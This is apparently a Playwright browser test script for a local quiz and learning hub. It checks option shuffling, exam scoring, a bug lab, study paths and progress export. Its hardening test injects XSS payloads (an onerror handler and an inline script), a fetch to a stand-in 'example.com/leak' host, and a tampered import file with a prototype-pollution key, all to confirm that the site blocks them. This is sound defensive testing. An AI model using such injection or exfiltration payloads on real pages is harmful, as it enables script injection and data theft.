#!/usr/bin/env node
// Browser test for self-testing and hardening: node tests/e2e/practice.js
// Quiz option order, retry, "my mistakes", the bug lab, study-path links, the Content-Security-Policy and tampered progress files.
const path = require('path');
const { pathToFileURL } = require('url');
const { chromium } = require('playwright');

const hub = pathToFileURL(path.join(__dirname, '..', '..', '1-learning-hub', 'automation-hub.html')).href;
const results = [], errors = [];
const check = (name, ok, extra = '') => results.push({ name, ok: !!ok, extra: String(extra) });
const stored = p => p.evaluate(() => JSON.parse(localStorage.getItem('automation-hub.v1') || '{}'));

(async () => {
  const browser = await chromium.launch();
  const open = async (label, expectBlocked = false) => {
    const ctx = await browser.newContext({ viewport: { width: 1280, height: 800 } });
    const p = await ctx.newPage(); p.setDefaultTimeout(8000);
    p.on('pageerror', e => errors.push(`${label} pageerror: ${e.message}`));
    p.on('console', m => { if (m.type() === 'error' && !expectBlocked && !/fonts\.(googleapis|gstatic)|ERR_/.test(m.text())) errors.push(`${label} console: ${m.text()}`); });
    return p;
  };
  const go = async (p, route) => { await p.goto(`${hub}#${route}`); await p.waitForFunction(() => !!document.querySelector('main h1')); };

  const optionOrder = async () => {
    const p = await open('order'); await go(p, '');
    const stats = await p.evaluate(async () => {
      const pos = {}; let total = 0;
      for (const m of MODULES) {
        location.hash = m.id; await new Promise(r => window.addEventListener('hashchange', () => setTimeout(r, 0), { once: true }));
        document.querySelectorAll('#quiz .q').forEach((q, k) => {
          const at = [...q.querySelectorAll('.opt')].findIndex(o => +o.dataset.j === m.quiz[k].a); pos[at] = (pos[at] || 0) + 1; total++;
        });
      }
      return { pos, total, expected: MODULES.reduce((a, m) => a + m.quiz.length, 0) };
    });
    const share = Math.max(...Object.values(stats.pos)) / stats.total;
    check('the correct answer is not concentrated in one position', stats.total === stats.expected && share < .36, JSON.stringify(stats.pos));
    const orders = () => p.locator('#quiz .q').evaluateAll(qs => qs.map(q => [...q.querySelectorAll('.opt')].map(o => o.dataset.j).join('')).join('|'));
    await go(p, 'playwright'); const before = await orders();
    await p.reload(); await p.waitForSelector('#quiz .opt');
    check('option order survives a reload', await orders() === before);
    check('no retry button before the first answer', await p.locator('#retryBtn').count() === 0);
    await p.locator('#quiz .opt').first().click(); await p.locator('#retryBtn').click();
    const ans = (await stored(p)).ans;
    check('"Try again" clears the answers and deals a new order', Object.keys(ans).length === 0 && await orders() !== before);
    check('"Try again" moves focus to the first option', await p.evaluate(() => document.activeElement === document.querySelector('#quiz .opt')));
  };

  const examScoring = async () => {
    const p = await open('exam'); await go(p, 'exams');
    await p.locator('[data-start="final"]').click(); await p.waitForSelector('.exambar');
    const answers = await p.evaluate(() => JSON.parse(sessionStorage.getItem('automation-hub.exam.v1')).items.map(q => [].concat(q.a)));
    for (let i = 0; i < answers.length; i++) for (const j of answers[i]) await p.locator(`.opt[data-i="${i}"][data-j="${j}"]`).click();
    await p.locator('#submitTop').click(); await p.waitForSelector('.result');
    check('a fully correct exam scores 40 / 40 after options are shuffled', /^40\s*\/\s*40$/.test((await p.locator('.result__score b').textContent()).trim()));
  };

  const mistakes = async () => {
    const p = await open('mistakes'); await go(p, 'quiz-mistakes');
    check('"My mistakes" explains itself when there are none', await p.locator('#mq').count() === 0 && await p.locator('main p.empty').count() === 1);
    await go(p, 'cypress');
    const right = await p.evaluate(() => MODULES.find(m => m.id === 'cypress').quiz[0].a);
    await p.locator(`#quiz .q[data-key="cypress:0"] .opt:not([data-j="${right}"])`).first().click();
    await go(p, ''); await p.locator('#weak a[href="#quiz-mistakes"]').click(); await p.waitForSelector('#mq .q');
    check('"My mistakes" holds exactly the wrong answer', await p.locator('#mq .q').count() === 1);
    await p.locator(`#mq .opt[data-j="${right}"]`).click();
    check('fixing a mistake corrects the saved answer', (await stored(p)).ans['cypress:0'] === right);
    await go(p, ''); check('a fixed mistake leaves the Home list', await p.locator('#weak').count() === 0);
    await go(p, 'quiz'); await p.locator('[data-mode="ai"]').click();
    check('the mixed quiz can be limited to one track', await p.evaluate(() => {
      const ai = new Set(MODULES.filter(m => m.track === 'ai').flatMap(m => m.quiz.map(q => q.q)));
      const shown = [...document.querySelectorAll('#mq .q__text')].map(e => e.textContent.replace(/^\d+\. /, ''));
      return shown.length === 10 && shown.every(q => ai.has(q));
    }));
  };

  const lab = async () => {
    const p = await open('lab'); await go(p, 'lab');
    const bugs = await p.evaluate(() => LAB.map(l => l.bug));
    check('the lab hides the explanations until a line is chosen', await p.locator('.lab .q__why').count() === 0);
    const wrong = bugs[0].includes(0) ? 1 : 0;
    await p.locator(`[data-lab="0"] .ln[data-l="${wrong}"]`).click();
    check('a wrong line is marked and the real defect is shown', await p.locator('[data-lab="0"] .ln.is-wrong').count() === 1 && await p.locator('[data-lab="0"] .ln.is-right').count() === bugs[0].length);
    check('choosing a line moves focus to the explanation', await p.evaluate(() => document.activeElement.classList.contains('q__why')));
    await p.locator('[data-lab="0"] [data-again]').click();
    for (let i = 0; i < bugs.length; i++) await p.locator(`[data-lab="${i}"] .ln[data-l="${bugs[i][bugs[i].length - 1]}"]`).click();
    check('finding every defect fills the counter', (await p.locator('#labCount').textContent()).trim() === `${bugs.length} / ${bugs.length}`);
    await p.reload(); await p.waitForSelector('#labCount');
    check('lab results are saved', (await p.locator('#labCount').textContent()).trim().startsWith(`${bugs.length} /`));
  };

  const studyPath = async () => {
    const p = await open('path'); await go(p, 'selenium'); await p.locator('#doneBtn').click(); await go(p, 'path');
    const r = await p.evaluate(() => ({ steps: document.querySelectorAll('.checklist > li').length, links: new Set([...document.querySelectorAll('.path__links a')].map(a => a.getAttribute('href').slice(1))).size,
      missing: MODULES.filter(m => !document.querySelector(`.path__links a[href="#${m.id}"]`)).map(m => m.id), done: [...document.querySelectorAll('.path__links a[href="#selenium"]')].every(a => a.textContent.includes('✓')) }));
    check('the study path leads to every module', r.missing.length === 0 && r.steps === 16, JSON.stringify(r));
    check('a finished module is ticked in the study path', r.done);
  };

  const hardening = async () => {
    const p = await open('csp', true); const outside = new Set();
    // a request the policy stops is still reported as started, then fails with "csp"; anything else really went out
    p.on('request', r => { if (/^https?:/.test(r.url()) && !/^https:\/\/fonts\.(googleapis|gstatic)\.com\//.test(r.url())) outside.add(r); });
    p.on('requestfailed', r => { if (r.failure().errorText === 'csp') outside.delete(r); });
    await go(p, 'agent-security');
    await p.evaluate(() => {
      document.querySelector('main').insertAdjacentHTML('beforeend', '<img src="data:x" onerror="window.pwned=1"><img src="https://example.com/leak?q=1">');
      const s = document.createElement('script'); s.textContent = 'window.pwned=2'; document.body.append(s);
      fetch('https://example.com/leak').catch(() => { window.fetchBlocked = true; });
    });
    await p.waitForTimeout(600);
    const r = await p.evaluate(() => ({ pwned: window.pwned, blocked: window.fetchBlocked }));
    check('the policy stops injected handlers and scripts', r.pwned === undefined, JSON.stringify(r));
    check('the policy stops data from leaving the page', r.blocked === true && outside.size === 0, [...outside].map(r => r.url()).join(', '));

    const q = await open('tampered'); await go(q, '');
    const evil = { app: 'automation-hub', version: 1, data: {
      pk: { br: 99, lang: 0, type: 0, infra: 0, dbg: 0, nope: 1 }, lab: { 0: 99, 77: 1, x: 1 }, try: { cypress: -1, nope: 3 },
      done: { nope: true, cypress: true }, fw: { 999: true }, ans: { 'nope:0': 1, 'cypress:99': 1, 'cypress:0:x': 1, 'cypress:1': [1], 'cypress:2': 50, 'cypress:3': 0 }, __proto__: null } };
    await q.locator('#importFile').setInputFiles({ name: 'p.json', mimeType: 'application/json', buffer: Buffer.from(JSON.stringify(evil).replace('"done":{', '"done":{"__proto__":true,')) });
    await q.waitForFunction(() => localStorage.getItem('automation-hub.v1'));
    const d = await stored(q);
    check('import drops unknown keys and out-of-range values', JSON.stringify([d.done, d.ans, d.lab, d.try, d.fw, Object.keys(d.pk).sort()]) ===
      JSON.stringify([{ cypress: true }, { 'cypress:3': 0 }, {}, {}, {}, ['dbg', 'infra', 'lang', 'type']]), JSON.stringify(d));
    for (const r of ['picker', 'lab', 'checklist', 'path', 'quiz-mistakes']) { await go(q, r); }
    check('every page opens after a tampered import', await q.locator('main h1').count() === 1);
  };

  // the Claude artifact viewer blocks normal downloads, so there the export must go through the viewer's own "downloads" service
  const viewerExport = async () => {
    const ctx = await browser.newContext(), p = await ctx.newPage(); p.on('pageerror', e => errors.push('viewer: ' + e.message));
    await p.addInitScript(() => { window.claude = { use: async n => (n === 'downloads' ? { save: async f => { window.saved = { name: f.filename, text: await f.data.text() }; return { status: 'saved' }; } } : null) }; });
    await p.goto(hub); await p.waitForTimeout(150); await p.evaluate(() => document.querySelector('#exportBtn').click());
    const saved = await p.waitForFunction(() => window.saved).then(h => h.jsonValue());
    check('in the artifact viewer the export uses its download service', /^automation-hub-progress-.*\.json$/.test(saved.name) && JSON.parse(saved.text).app === 'automation-hub', JSON.stringify(saved).slice(0, 200));
  };

  const parts = [viewerExport, optionOrder, examScoring, mistakes, lab, studyPath, hardening];
  (await Promise.allSettled(parts.map(f => f()))).forEach((r, i) => { if (r.status === 'rejected') errors.push(`${parts[i].name}: ${r.reason.message}`); });
  await browser.close();
  for (const r of results) console.log(`${r.ok ? 'PASS' : 'FAIL'}  ${r.name}${r.ok ? '' : '  ' + r.extra}`);
  if (errors.length) console.log('\nBrowser errors:\n' + errors.join('\n'));
  const bad = results.filter(r => !r.ok).length;
  console.log(`\n${results.length - bad}/${results.length} checks passed, ${errors.length} browser errors`);
  process.exit(bad || errors.length ? 1 : 0);
})().catch(e => { console.error(e); process.exit(1); });
